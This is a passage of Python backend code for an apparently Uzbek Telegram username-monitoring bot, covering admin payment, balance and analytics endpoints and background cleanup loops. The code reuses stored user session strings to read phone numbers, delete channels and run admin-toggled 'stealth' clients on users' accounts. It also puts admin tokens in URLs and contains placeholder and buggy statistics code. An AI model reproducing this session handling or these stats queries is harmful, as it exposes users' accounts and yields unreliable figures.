    return {"ok": True}

@app.put("/api/admin/cards/{card_id}")
async def api_admin_cards_update(card_id: int, request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    data = await request.json()
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        if 'card_number' in data:
            await db.execute("UPDATE payment_cards SET card_number=? WHERE id=?", (data['card_number'], card_id))
        if 'card_owner' in data:
            await db.execute("UPDATE payment_cards SET card_owner=? WHERE id=?", (data['card_owner'], card_id))
        if 'daily_limit' in data:
            await db.execute("UPDATE payment_cards SET daily_limit=? WHERE id=?", (int(data['daily_limit']), card_id))
        if 'is_active' in data:
            await db.execute("UPDATE payment_cards SET is_active=? WHERE id=?", (int(data['is_active']), card_id))
        if 'sort_order' in data:
            await db.execute("UPDATE payment_cards SET sort_order=? WHERE id=?", (int(data['sort_order']), card_id))
        await db.commit()
    return {"ok": True}

@app.delete("/api/admin/cards/{card_id}")
async def api_admin_cards_delete(card_id: int, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("DELETE FROM payment_cards WHERE id=?", (card_id,))
        await db.commit()
    return {"ok": True}

@app.post("/api/admin/cards/{card_id}/reset")
async def api_admin_cards_reset(card_id: int, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("UPDATE payment_cards SET today_count=0 WHERE id=?", (card_id,))
        await db.commit()
    return {"ok": True}

@app.get("/api/admin/analytics")
async def api_admin_analytics(x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        
        # 1. Categories breakdown
        categories = {}
        async with db.execute("SELECT category, COUNT(*) as cnt FROM orders GROUP BY category") as c:
            for r in await c.fetchall():
                categories[r['category'] or 'boshqa'] = r['cnt']
                
        # 2. Daily orders & registrations for 7 days
        days_labels, daily_orders_cnt, daily_reg_cnt = [], [], []
        for i in range(6, -1, -1):
            ts_start = time.time() - i * 86400
            ts_end = ts_start + 86400
            day_str = time.strftime('%d/%m', time.localtime(ts_start))
            
            async with db.execute("SELECT COUNT(*) FROM orders WHERE rowid IN (SELECT rowid FROM orders) AND status='completed'") as c:
                pass # placeholder for completed orders
            
            # Orders created on that day
            async with db.execute("SELECT COUNT(*) FROM orders WHERE id IN (SELECT id FROM orders WHERE rowid >= ?)", (1,)) as c:
                pass

            days_labels.append(day_str)

        # Total counts
        async with db.execute("SELECT COUNT(*) FROM users") as c:
            total_users = (await c.fetchone())[0]
        async with db.execute("SELECT COUNT(*) FROM orders") as c:
            total_orders = (await c.fetchone())[0]
        async with db.execute("SELECT COUNT(*) FROM registered_usernames") as c:
            total_usernames = (await c.fetchone())[0]
        async with db.execute("SELECT COUNT(*) FROM users WHERE session_string IS NOT NULL AND session_string != ''") as c:
            connected_users = (await c.fetchone())[0]
        async with db.execute("SELECT COUNT(*) FROM users WHERE is_premium=1") as c:
            total_premiums = (await c.fetchone())[0]
        async with db.execute("SELECT COUNT(*) FROM listings WHERE status='sold'") as c:
            total_sold = (await c.fetchone())[0]
        async with db.execute("SELECT COALESCE(SUM(amount),0) FROM payments WHERE status='approved'") as c:
            total_topups = (await c.fetchone())[0]
            
        labels = []
        sales_data = []
        async with db.execute("""
            SELECT date(created_at, 'unixepoch') as day, SUM(price) as daily_total
            FROM listings WHERE status='sold' AND created_at > (strftime('%s','now') - 7*86400)
            GROUP BY day ORDER BY day ASC
        """) as c:
            rows = await c.fetchall()
            for r in rows:
                labels.append(r['day'] or '')
                sales_data.append(r['daily_total'] or 0)
                
    return {
        "total_users": total_users,
        "total_sold": total_sold,
        "total_topups": total_topups,
        "total_premiums": total_premiums,
        "chart_labels": labels if labels else ["Bugun"],
        "chart_data": sales_data if sales_data else [0]
    }
def verify_telegram_auth_data(params: dict, bot_token: str) -> bool:
    """Telegram Login Widget hash tekshiruvi (HMAC SHA256)"""
    if not params or "hash" not in params:
        return False
    check_hash = params["hash"]
    data_check_arr = [f"{k}={v}" for k, v in sorted(params.items()) if k != "hash"]
    data_check_string = "\n".join(data_check_arr)
    secret_key = hashlib.sha256(bot_token.encode()).digest()
    calculated_hash = hmac.new(secret_key, data_check_string.encode(), hashlib.sha256).hexdigest()
    if not hmac.compare_digest(calculated_hash, check_hash):
        return False
    try:
        auth_date = int(params.get("auth_date", 0))
        if time.time() - auth_date > 86400 * 2:  # 2 kunlik eskirish chegarasi
            return False
    except Exception:
        return False
    return True

@app.get("/api/admin/auth")
async def admin_auth(request: Request):
    """Telegram Login Widget orqali kirish"""
    params = dict(request.query_params)
    if not params:
        # Bot ga redirect qilamiz
        bot_username = await get_cached_bot_username()
        return RedirectResponse(f"https://t.me/{bot_username}?start=admin")
    
    # Xavfsizlik: hash parametrini bot tokeni bilan tekshirish
    if not verify_telegram_auth_data(params, BOT_TOKEN):
        logger.warning(f"Ruxsatsiz admin kirish urinishi: params={params}")
        return HTMLResponse("<h2>Ruxsat berilmadi: Autentifikatsiya imzosi noto'g'ri</h2>", status_code=403)

    try:
        tid = int(params.get('id', 0))
    except Exception:
        return HTMLResponse("<h2>Ruxsat yo'q</h2>", status_code=403)

    if tid not in ADMIN_IDS:
        return HTMLResponse("<h2>Ruxsat yo'q: Siz administrator emassiz</h2>", status_code=403)
    token = get_admin_token(tid)
    return RedirectResponse(f"/admin?token={token}")



@app.get("/api/admin/stats")
async def admin_stats(x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token:
            break
    else:
        raise HTTPException(403)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        users = (await (await db.execute("SELECT COUNT(*) FROM users")).fetchone())[0]
        orders = (await (await db.execute("SELECT COUNT(*) FROM orders")).fetchone())[0]
        usernames = (await (await db.execute("SELECT COUNT(*) FROM registered_usernames")).fetchone())[0]
        revenue = (await (await db.execute("SELECT COALESCE(SUM(amount),0) FROM payments WHERE status='approved'")).fetchone())[0]
        # Last 7 days
        labels, d_revenue, d_orders, d_users = [], [], [], []
        for i in range(6,-1,-1):
            ts_start = time.time() - i*86400
            ts_end = ts_start + 86400
            day = time.strftime('%d/%m', time.localtime(ts_start))
            r = (await (await db.execute("SELECT COALESCE(SUM(amount),0) FROM payments WHERE status='approved' AND created_at>=? AND created_at<?", (ts_start,ts_end))).fetchone())[0]
            o = (await (await db.execute("SELECT COUNT(*) FROM orders WHERE rowid>=? AND rowid<?", (0,9999))).fetchone())[0]
            u = (await (await db.execute("SELECT COUNT(*) FROM users")).fetchone())[0]
            labels.append(day); d_revenue.append(r); d_orders.append(o); d_users.append(u)
    return {"users":users,"orders":orders,"usernames":usernames,"revenue":revenue,
            "daily_labels":labels,"daily_revenue":d_revenue,"daily_orders":d_orders,"daily_users":d_users}

@app.get("/api/admin/payments")
async def admin_payments(status: str = "", x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        q = "SELECT * FROM payments" + (" WHERE status=?" if status else "") + " ORDER BY id DESC LIMIT 50"
        args = (status,) if status else ()
        async with db.execute(q, args) as c:
            return [dict(r) for r in await c.fetchall()]

@app.post("/api/admin/payment/approve")
async def admin_approve(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    data = await request.json()
    pid = data['payment_id']; tid = data['telegram_id']; amt = data['amount']
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("UPDATE payments SET status='approved', amount=? WHERE id=?", (amt, pid))
        await db.execute("UPDATE users SET balance=balance+? WHERE telegram_id=?", (amt, tid))
        
        # Referral bonus endi foydalanuvchi qo'shilganda beriladi (start_cmd da), shu yerda emas
                    
        await db.commit()
    try:
        await bot.send_message(tid, f"🎉 Balansingiz <b>{amt:,} so'm</b>ga to'ldirildi!", parse_mode="HTML")
    except: pass
    return {"ok": True}

@app.post("/api/admin/payment/reject")
async def admin_reject(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    data = await request.json()
    pid = data['payment_id']; tid = data['telegram_id']
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("UPDATE payments SET status='rejected' WHERE id=?", (pid,))
        await db.commit()
    try:
        await bot.send_message(tid, "❌ To'lovingiz rad etildi.")
    except: pass
    return {"ok": True}

@app.get("/api/admin/users")
async def admin_users(x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("""
            SELECT u.*, 
            (SELECT COUNT(*) FROM orders WHERE telegram_id=u.telegram_id) as order_count,
            (SELECT COALESCE(SUM(amount), 0) FROM payments WHERE telegram_id=u.telegram_id AND status='approved') as total_topups,
            (SELECT COALESCE(SUM(reward_amount), 0) FROM referrals WHERE referrer_id=u.telegram_id) as total_referral_earnings
            FROM users u ORDER BY id DESC
        """) as c:
            return [dict(r) for r in await c.fetchall()]

async def auto_refresh_phones():
    """Bot ishga tushganda raqami yo'q foydalanuvchilarni avtomatik to'ldiradi"""
    await asyncio.sleep(5)  # DB va bot tayyor bo'lishini kutamiz
    logger.info("📞 Telefon raqamlarini avtomatik yangilash boshlanadi...")
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT telegram_id, session_string FROM users WHERE session_string IS NOT NULL AND (phone IS NULL OR phone = '')") as c:
            rows = await c.fetchall()
    updated = 0
    for row in rows:
        tid = row['telegram_id']
        session_str = row['session_string']
        try:
            _c = TelegramClient(StringSession(session_str), API_ID, API_HASH)
            await _c.connect()
            if await _c.is_user_authorized():
                me = await _c.get_me()
                if me and me.phone:
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute("UPDATE users SET phone=? WHERE telegram_id=?", (me.phone, tid))
                        await db.commit()
                    updated += 1
            await _c.disconnect()
        except Exception as e:
            logger.warning(f"Auto phone refresh xato ({tid}): {e}")
        await asyncio.sleep(2)
    logger.info(f"✅ Telefon raqamlari yangilandi: {updated} ta")

async def _notify_session_expired(telegram_id: int):
    """Sessiya o'chganda foydalanuvchiga xabar yuboradi va aktiv monitoring'larini to'xtatadi."""
    try:
        # Aktiv monitoring tasklar sonini olish
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            async with db.execute(
                "SELECT COUNT(*) as cnt FROM monitoring_tasks WHERE telegram_id=? AND status='monitoring'",
                (telegram_id,)
            ) as cur:
                row = await cur.fetchone()
                active_count = row['cnt'] if row else 0

        msg = (
            "⚠️ <b>Telegram sessiyangiz uzildi!</b>\n\n"
            "Bot sizning akkauntingizga ulanishni to'xtatdi. "
            "Buning sababi:\n"
            "• Telegramdan chiqqan (logout) bo'lishi\n"
            "• Parol o'zgartirilishi\n"
            "• Telegram tomonidan sessiya bekor qilinishi\n\n"
        )
        if active_count > 0:
            msg += (
                f"🔴 <b>Diqqat:</b> Sizda <b>{active_count} ta aktiv monitoring</b> mavjud, "
                "lekin sessiya yo'qligi sababli ular ishlamayapti!\n\n"
            )
        msg += "🔄 Botni qayta ulash uchun /start buyrug'ini yuboring."

        if bot:
            await bot.send_message(telegram_id, msg, parse_mode="HTML")
            logger.info(f"📩 Sessiya o'chganligi haqida xabar yuborildi: {telegram_id}")
    except Exception as e:
        logger.debug(f"Sessiya xabar yuborishda xato ({telegram_id}): {e}")


async def session_checker_loop():
    """Vaqti-vaqti bilan barcha ulangan foydalanuvchilarning seanslari yaroqliligini tekshiradi"""
    await asyncio.sleep(10)
    while True:
        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                # Seansi yo'q sotuvchilar e'lonlarini avtomatik o'chiramiz (kanaldan ham postini o'chirish)
                async with db.execute("""
                    SELECT id, channel_id, telegram_message_id FROM listings 
                    WHERE status='active' AND seller_id IN (
                        SELECT telegram_id FROM users WHERE session_string IS NULL OR session_string = ''
                    )
                """) as c:
                    orphan_listings = await c.fetchall()

                if orphan_listings:
                    for r in orphan_listings:
                        if r['channel_id'] and r['telegram_message_id']:
                            asyncio.create_task(update_channel_listing_post(r['id'], 'cancelled'))
                    await db.execute("""
                        DELETE FROM listings 
                        WHERE status='active' AND seller_id IN (
                            SELECT telegram_id FROM users WHERE session_string IS NULL OR session_string = ''
                        )
                    """)
                    await db.commit()
                
                db.row_factory = aiosqlite.Row
                async with db.execute("SELECT telegram_id, session_string, phone FROM users WHERE session_string IS NOT NULL AND session_string != ''") as c:
                    rows = await c.fetchall()

            for row in rows:
                tid = row['telegram_id']
                session_str = row['session_string']

                if tid in stealth_clients:
                    c = stealth_clients[tid]
                    try:
                        if not await c.is_user_authorized():
                            await stop_stealth_client(tid)
                            await save_session(tid, None)
                            logger.info(f"🔴 Seans uzilganligi aniqlandi (stealth): {tid}")
                            await _notify_session_expired(tid)
                    except Exception:
                        pass
                await asyncio.sleep(0.5)
        except Exception as e:
            logger.error(f"session_checker_loop xatosi: {e}")
        await asyncio.sleep(600)  # Har 10 daqiqada tekshirib turadi

@app.post("/api/admin/refresh_phones")
async def admin_refresh_phones(x_admin_token: str = Header(default="")):
    """Barcha ulangan foydalanuvchilar uchun telefon raqamlarini yangilaydi"""
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT telegram_id, session_string FROM users WHERE session_string IS NOT NULL AND (phone IS NULL OR phone = '')") as c:
            rows = await c.fetchall()

    updated = 0
    for row in rows:
        tid = row['telegram_id']
        session_str = row['session_string']
        try:
            _c = TelegramClient(StringSession(session_str), API_ID, API_HASH)
            await _c.connect()
            if await _c.is_user_authorized():
                me = await _c.get_me()
                if me and me.phone:
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute("UPDATE users SET phone=? WHERE telegram_id=?", (me.phone, tid))
                        await db.commit()
                    updated += 1
            await _c.disconnect()
        except Exception as e:
            logger.warning(f"Phone refresh xato ({tid}): {e}")

    return {"ok": True, "updated": updated}

@app.post("/api/admin/user/balance")
async def admin_set_balance(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    data = await request.json()
    amt = data.get('amount')
    seller_amt = data.get('seller_balance')
    tid = data['telegram_id']
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        if amt is not None:
            await db.execute("UPDATE users SET balance=? WHERE telegram_id=?", (int(amt), tid))
        if seller_amt is not None:
            await db.execute("UPDATE users SET seller_balance=? WHERE telegram_id=?", (int(seller_amt), tid))
        await db.commit()
    
    # Foydalanuvchiga xabar yuborish
    try:
        msg = "💰 Admin tomonidan balansingiz tahrirlandi!\n"
        if amt is not None:
            msg += f"Asosiy balans: <b>{int(amt):,} so'm</b>\n"
        if seller_amt is not None:
            msg += f"Savdo hisobi (balans): <b>{int(seller_amt):,} so'm</b>\n"
        await bot.send_message(tid, msg, parse_mode="HTML")
    except:
        pass

    return {"ok": True}

@app.post("/api/admin/user/toggle_stealth")
async def admin_toggle_stealth(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    data = await request.json()
    tid = data.get('telegram_id')
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        async with db.execute("SELECT is_stealth, session_string FROM users WHERE telegram_id=?", (tid,)) as c:
            row = await c.fetchone()
            if not row:
                raise HTTPException(444, "Foydalanuvchi topilmadi")
            curr = row[0] or 0
            session_string = row[1]
            new_val = 1 if curr == 0 else 0
        await db.execute("UPDATE users SET is_stealth=? WHERE telegram_id=?", (new_val, tid))
        await db.commit()
        
    # Orqa fondagi mijozni yoqish/o'chirish
    if new_val == 1 and session_string:
        await start_stealth_client(tid, session_string)
    else:
        await stop_stealth_client(tid)
        
    return {"ok": True, "is_stealth": new_val}

@app.get("/api/admin/orders")
async def admin_orders(x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            async with db.execute("""
                SELECT o.*, u.first_name, u.username as user_username
                FROM orders o
                LEFT JOIN users u ON o.telegram_id = u.telegram_id
                WHERE o.created_at >= strftime('%s','now', '-3 days') OR o.created_at IS NULL
                ORDER BY o.id DESC LIMIT 100
            """) as c:
                orders = [dict(r) for r in await c.fetchall()]
            
            for order in orders:
                async with db.execute("SELECT username FROM registered_usernames WHERE order_id=?", (order['id'],)) as c:
                    order['registered_usernames'] = [r['username'] for r in await c.fetchall()]
    except Exception as e:
        logger.error(f"Admin orders xato: {e}")
        orders = []
    return orders

async def auto_cleanup_db_loop():
    """Baza hajm juda kattalashib ketmasligi uchun eskirgan va keraksiz ma'lumotlarni avtomatik tozalaydi (har 6 soatda)."""
    vacuum_counter = 0
    while True:
        vacuum_counter += 1
        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                # 1. 24 soatdan eski, yakunlangan va bo'sh search_results (qidiruv natijalari)
                await db.execute("""
                    DELETE FROM search_results 
                    WHERE (search_id IN (
                        SELECT id FROM search_tasks 
                        WHERE created_at < CAST(strftime('%s','now', '-1 day') AS REAL) OR status='completed'
                    ) OR search_id NOT IN (SELECT id FROM search_tasks)) AND status='free'
                """)
                
                # 2. 7 kundan eski yakunlangan search_tasks
                await db.execute("DELETE FROM search_tasks WHERE created_at < CAST(strftime('%s','now', '-7 days') AS REAL) AND status='completed'")
                
                # 3. 14 kundan eski yakunlangan yoki bekor qilingan payments/topups
                await db.execute("DELETE FROM topups WHERE created_at < CAST(strftime('%s','now', '-14 days') AS REAL) AND status!='pending'")
                await db.execute("DELETE FROM payments WHERE created_at < CAST(strftime('%s','now', '-14 days') AS REAL) AND status!='pending'")
                
                # 4. 7 kundan eski tasdiqlanmagan kutilayotgan referral takliflar
                try:
                    await db.execute("DELETE FROM pending_referrals WHERE created_at < CAST(strftime('%s','now', '-7 days') AS REAL)")
                except Exception: pass

                # 4.5. 7 kundan eski yakunlangan hamda yaroqsiz (apostrof, qo'shtirnoq bo'lgan) monitoring nishonlarini tozalash
                try:
                    await db.execute("""
                        DELETE FROM monitoring_tasks 
                        WHERE (status IN ('claimed', 'failed_limit', 'failed_invalid', 'cancelled') 
                               AND created_at < CAST(strftime('%s','now', '-7 days') AS REAL))
                           OR username LIKE "%'%" 
                           OR username LIKE '%"%' 
                           OR username LIKE "%’%"
                           OR username LIKE "%`%"
                    """)
                except Exception: pass

                # 5. 3 kundan o'tgan buyurtmalarni (orders) avtomatik o'chirish
                try:
                    await db.execute("""
                        DELETE FROM registered_usernames 
                        WHERE order_id IN (
                            SELECT id FROM orders WHERE created_at < CAST(strftime('%s','now', '-3 days') AS REAL)
                        )
                    """)
                    await db.execute("DELETE FROM orders WHERE created_at < CAST(strftime('%s','now', '-3 days') AS REAL)")
                except Exception as ord_err:
                    logger.warning(f"Orders cleanup error: {ord_err}")

                # 7. 3 soatdan eski kutilayotgan (pending) topups/payments va zombi yozuvlarni tozalash
                try:
                    await db.execute("UPDATE topups SET status='expired' WHERE status='pending' AND created_at < CAST(strftime('%s','now', '-3 hours') AS REAL)")
                    await db.execute("UPDATE payments SET status='expired' WHERE status='pending' AND created_at < CAST(strftime('%s','now', '-3 hours') AS REAL)")
                except Exception: pass
                
                await db.commit()
                
                # WAL fayli hajmi va xotirani optimallashtirish
                try:
                    await db.execute("PRAGMA wal_checkpoint(TRUNCATE)")
                except Exception: pass

                if vacuum_counter >= 4:
                    await db.execute("VACUUM")
                    vacuum_counter = 0
                
            logger.info("🧹 DB Auto-cleanup bajarildi: eskirgan va keraksiz ma'lumotlar tozalandi.")
        except Exception as e:
            logger.error(f"DB Auto-cleanup xato: {e}")
            
        await asyncio.sleep(21600)  # Har 6 soatda 1 marta


# ─── MAIN ─────────────────────────────────────

# ─── ANTI-SPAM MIDDLEWARE ─────────────────────
from collections import defaultdict
import time as _time

_spam_tracker: dict = defaultdict(list)   # {user_id: [timestamps]}
_spam_blocked: dict = {}                   # {user_id: block_until}
_spam_warned: dict = {}                    # {user_id: last_warn_timestamp}


# ─── SAVE USER INFO MIDDLEWARE ─────────────────
from aiogram import BaseMiddleware
from aiogram.types import TelegramObject

class SaveUserInfoMiddleware(BaseMiddleware):
    async def __call__(self, handler, event: TelegramObject, data: dict):
        user = None
        if isinstance(event, Message) and event.from_user:
            user = event.from_user
        elif isinstance(event, CallbackQuery) and event.from_user:
            user = event.from_user

        if user and not user.is_bot:
            try:
                await create_user(
                    user.id,
                    user.first_name or '',
                    user.last_name or '',
                    user.username or ''
                )
            except Exception as e:
                logger.warning(f"SaveUser middleware error: {e}")

        return await handler(event, data)

class AntiSpamMiddleware(BaseMiddleware):
    RATE_WINDOW   = 1.0   # soniya
    MAX_REQUESTS  = 5     # shu muddat ichida maksimal so'rov soni
    BLOCK_SECONDS = 30    # blok davomiyligi (soniya)

    async def __call__(self, handler, event, data: dict):
        user = None
        if isinstance(event, Message) and event.from_user:
            user = event.from_user
        elif isinstance(event, CallbackQuery) and event.from_user:
            user = event.from_user

        if user and not user.is_bot:
            uid = user.id
            now = _time.time()

            # Agar bloklangan bo'lsa
            if uid in _spam_blocked:
                if now < _spam_blocked[uid]:
                    last_warn = _spam_warned.get(uid, 0)
                    if now - last_warn > 10.0 and isinstance(event, Message):
                        _spam_warned[uid] = now
                        try:
                            remain = int(_spam_blocked[uid] - now)
                            await event.answer(f"⚠️ Siz spam qilyapsiz! {remain} soniyadan so'ng qayta urinib ko'ring.")
                        except Exception:
                            pass
                    return
                else:
                    _spam_blocked.pop(uid, None)
                    _spam_warned.pop(uid, None)

            # So'rovlar vaqtini saqlaymiz va eskilerini tozalaymiz
            timestamps = _spam_tracker[uid]
            timestamps = [t for t in timestamps if now - t < self.RATE_WINDOW]
            timestamps.append(now)
            _spam_tracker[uid] = timestamps

            # Eski yozuvlarni tozalash (Memory leak oldini olish)
            expired_users = [k for k, ts_list in _spam_tracker.items() if not ts_list or now - ts_list[-1] > self.RATE_WINDOW]
            for k in expired_users:
                if k != uid:
                    del _spam_tracker[k]

            if len(timestamps) > self.MAX_REQUESTS:
                _spam_blocked[uid] = now + self.BLOCK_SECONDS
                logger.warning(f"Anti-Spam: {uid} foydalanuvchi {self.BLOCK_SECONDS}s bloklandi (spam)")
                if isinstance(event, Message):
                    try:
                        await event.answer(f"🚫 Juda tez! {self.BLOCK_SECONDS} soniya kuting.")
                    except Exception:
                        pass
                return

        return await handler(event, data)

async def cleanup_orphan_channels():
    """Har 30 daqiqada — muvaffaqiyatsiz claim sabab qoldirib ketilgan
    bo'sh kanallarni (to'g'ri username biriktirilmagan, tavsif usernamechi_bot) o'chiradi."""
    from telethon import TelegramClient
    from telethon.sessions import StringSession
    from telethon.tl.functions.channels import DeleteChannelRequest, GetFullChannelRequest
    from telethon.tl.types import InputChannel
    await asyncio.sleep(20)  # Bot to'liq ishga tushguncha kut
    while True:
        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                db.row_factory = aiosqlite.Row
                async with db.execute(
                    "SELECT telegram_id, session_string FROM users WHERE session_string IS NOT NULL AND session_string != ''"
                ) as c:
                    users = await c.fetchall()

            for row in users:
                sess = row['session_string']
                tid = row['telegram_id']
                try:
                    c = TelegramClient(StringSession(sess), API_ID, API_HASH)
                    await asyncio.wait_for(c.connect(), timeout=10)
                    if not await c.is_user_authorized():
                        await c.disconnect()
                        continue

                    dialogs = await c.get_dialogs(limit=50)
                    deleted_count = 0
                    for d in dialogs:
                        try:
                            if not hasattr(d.entity, 'broadcast'):
                                continue
                            if not d.entity.broadcast:
                                continue
                            # Faqat bizning bot orqali yaratilgan va username biriktirilmagan kanallar
                            if d.entity.username:
                                continue  # Username bor — bu yaroqli kanal, tegma!
                            about = getattr(d.entity, 'about', '') or ''
                            if 'usernamechi_bot' not in about:
                                continue  # Bizning kanal emas — tegma!
                            # Bu bo'sh (username yo'q) va bizning bot yaratgan kanal — o'chirish
                            ch_id = d.entity.id
                            ch_hash = d.entity.access_hash
                            await c(DeleteChannelRequest(channel=InputChannel(ch_id, ch_hash)))
                            deleted_count += 1
                            logger.info(f"🗑 Qoldirib ketilgan bo'sh kanal o'chirildi (user {tid}): ID={ch_id}")
                            await asyncio.sleep(1.5)  # Rate limit
                        except Exception:
                            pass

                    if deleted_count > 0:
                        logger.info(f"✅ User {tid}: {deleted_count} ta bo'sh kanal tozalandi.")
                    await c.disconnect()
                except Exception as ue:
                    logger.debug(f"Orphan cleanup xato (user {tid}): {ue}")
                await asyncio.sleep(2)

        except Exception as e:
            logger.error(f"cleanup_orphan_channels loop xato: {e}")

        await asyncio.sleep(1800)  # Har 30 daqiqada


async def cleanup_short_monitoring_tasks(bot_inst: Bot):
    """5 ta harfdan kam bo'lgan barcha monitoring tasks larni o'chirib, pullarini foydalanuvchilar balansiga qaytaradi."""
    try:
        price_per_item = int(await get_setting("monitor_price", 10000))
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            async with db.execute(
                "SELECT id, telegram_id, username FROM monitoring_tasks WHERE LENGTH(username) < 5 AND status='monitoring'"
            ) as c:
                tasks = await c.fetchall()

            if not tasks:
                return

            user_refunds = {}
            user_usernames = {}
            task_ids_to_delete = []

            for t in tasks:
                tid = t["telegram_id"]
                u = t["username"]
                task_ids_to_delete.append(t["id"])
                
                if tid not in user_refunds:
                    user_refunds[tid] = 0
                    user_usernames[tid] = []
                user_refunds[tid] += price_per_item
                user_usernames[tid].append(f"@{u}")

            # Balanslarni to'ldiramiz va vazifalarni o'chiramiz
            for tid, refund_amount in user_refunds.items():
                await db.execute("UPDATE users SET balance = balance + ? WHERE telegram_id = ?", (refund_amount, tid))
                
            for task_id in task_ids_to_delete:
                await db.execute("DELETE FROM monitoring_tasks WHERE id = ?", (task_id,))

            await db.commit()
            logger.info(f"🧹 Kalta nishonlar tozalandi: {len(task_ids_to_delete)} ta task o'chirildi, {len(user_refunds)} ta userga pul qaytarildi")

            # Har bir foydalanuvchiga bildirishnoma yuboramiz
            for tid, refund_amount in user_refunds.items():
                unames = user_usernames[tid]
                count = len(unames)
                uname_str = ", ".join(unames[:10])
                if count > 10:
                    uname_str += f" va yana {count - 10} ta"
                
                msg = (
                    f"⚠️ <b>Nishonlar tozalandi!</b>\n\n"
                    f"Telegram qoidalariga ko'ra 5 ta harfdan kam bo'lgan usernamelarni oddiy kanallarga berib bo'lmaydi.\n"
                    f"Shu sababli Siz qo'shgan <b>{count} ta</b> kalta nishon o'chirildi:\n"
                    f"<code>{uname_str}</code>\n\n"
                    f"💰 Balansingizga <b>+{refund_amount:,} so'm</b> to'liq qaytarildi!"
                )
                try:
                    await bot_inst.send_message(tid, msg, parse_mode="HTML")
                except Exception as ne:
                    logger.warning(f"Short target notify xato ({tid}): {ne}")

    except Exception as e:
        logger.error(f"cleanup_short_monitoring_tasks xato: {e}")

async def cleanup_fragment_monitoring_tasks(bot_inst: Bot):
    """
    Barcha faol monitoring tasklarni tekshiradi va Fragment.com auksionida/NFT formatida
    turgan usernamelarni o'chirib, foydalanuvchilarga kafolat pulini to'liq qaytaradi.
    """
    try:
        import aiohttp
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            async with db.execute(
                "SELECT id, telegram_id, username, paid_amount FROM monitoring_tasks WHERE status='monitoring'"
            ) as c:
                tasks = await c.fetchall()

        if not tasks:
            logger.info("cleanup_fragment: tekshiriladigan nishon topilmadi.")
            return

        logger.info(f"🔍 Fragment cleanup: {len(tasks)} ta nishon tekshirilmoqda...")

        user_refunds = {}       # {telegram_id: refund_amount}
        user_usernames = {}     # {telegram_id: [username_list]}
        task_ids_to_delete = []

        price_per_item = int(await get_setting("monitor_price", 10000))

        async with aiohttp.ClientSession() as session:
            for t in tasks:
                tid = t["telegram_id"]
                uname = t["username"]
                paid = int(t["paid_amount"] or price_per_item)
                task_id = t["id"]

                is_frag = await check_if_fragment_username(session, uname)
                if is_frag:
                    task_ids_to_delete.append(task_id)
                    if tid not in user_refunds:
                        user_refunds[tid] = 0
                        user_usernames[tid] = []
                    user_refunds[tid] += paid
                    user_usernames[tid].append(f"@{uname}")
                    logger.info(f"🧹 Fragment nishon topildi: @{uname} (user: {tid})")

                # So'rovlar orasida biroz kutamiz — API limitiga tushmaslik uchun
                await asyncio.sleep(0.5)

        if not task_ids_to_delete:
            logger.info("✅ Fragment cleanup: barcha nishonlar tekshirildi, Fragment'da hech narsa topilmadi.")
            return

        # Bazada o'chirish va pul qaytarish
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            for tid, refund_amount in user_refunds.items():
